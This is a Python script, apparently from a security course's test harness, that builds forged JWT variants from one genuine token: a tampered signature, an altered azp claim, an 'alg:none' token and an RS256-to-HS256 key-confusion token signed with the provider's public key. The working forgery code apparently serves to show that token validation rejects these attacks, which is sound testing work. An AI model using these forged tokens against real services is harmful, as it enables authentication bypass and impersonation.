#!/usr/bin/env python3
"""c10-unit24/harness/forge24.py — the probe's forge.py (spring-security-complete/_research/s4b-probe-2026-12-05/scripts/forge.py), unchanged in
what it builds: from ONE genuine token file, variants into OUT (700 / 600), each changing ONE thing; prints names and lengths only.
usage: python3 -I -B forge24.py TOKEN_FILE PUBKEY_PEM OUT
  1-genuine        the token as issued
  2-sig8           8 characters in the middle of the signature replaced (each by a different base64url character)
  3-payload        one claim changed (azp -> "someone-else"), header and signature kept
  4-none           header {"alg":"none","typ":"JWT"}, the same payload, an empty signature (the "alg:none" attack)
  5-hs256-pubkey   header {"alg":"HS256","typ":"JWT",kid kept}, the same payload, HMAC-SHA256 keyed with the provider's PUBLIC key PEM
                   (the RS256 -> HS256 "key confusion" attack - anyone can build it: the key set is public)
It also writes OUT/../sig8-at (the index of the first changed character in the whole token string — for the slide's marks)."""
import base64, hashlib, hmac, json, os, sys

def b64d(s): return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))
def b64e(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

tok = open(sys.argv[1]).read().strip(); pem = open(sys.argv[2], "rb").read(); out = sys.argv[3]
os.makedirs(out, exist_ok=True); os.chmod(out, 0o700)
h, p, s = tok.split(".")
hdr = json.loads(b64d(h)); pl = json.loads(b64d(p))
A = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_"
mid = len(s) // 2
s8 = s[:mid] + "".join(A[(A.index(c) + 7) % 64] for c in s[mid:mid + 8]) + s[mid + 8:]
pl2 = dict(pl); pl2["azp"] = "someone-else"
none_h = b64e(json.dumps({"alg": "none", "typ": "JWT"}, separators=(",", ":")).encode())
hs_h = b64e(json.dumps({"alg": "HS256", "typ": "JWT", "kid": hdr.get("kid")}, separators=(",", ":")).encode())
hs_sig = b64e(hmac.new(pem, (hs_h + "." + p).encode(), hashlib.sha256).digest())
v = {"1-genuine": tok, "2-sig8": f"{h}.{p}.{s8}", "3-payload": f"{h}.{b64e(json.dumps(pl2, separators=(',', ':')).encode())}.{s}",
     "4-none": f"{none_h}.{p}.", "5-hs256-pubkey": f"{hs_h}.{p}.{hs_sig}"}
for k, t in v.items():
    fn = os.path.join(out, k)
    with open(os.open(fn, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600), "w") as f: f.write(t)
    parts = t.split(".")
    print(f"  {k}: parts={len(parts)} lengths={[len(x) for x in parts]} header alg={json.loads(b64d(parts[0])).get('alg')}")
print(f"  changed signature characters in 2-sig8: {sum(1 for x, y in zip(s, s8) if x != y)} · payload part shared by 1, 2, 4, 5: "
      f"{len({t.split('.')[1] for k, t in v.items() if k != '3-payload'}) == 1} · 4-none signature empty: {v['4-none'].endswith('.')}")
with open(os.open(os.path.join(os.path.dirname(os.path.abspath(out)), "sig8-at"), os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600), "w") as f: f.write(str(len(h) + 1 + len(p) + 1 + mid))
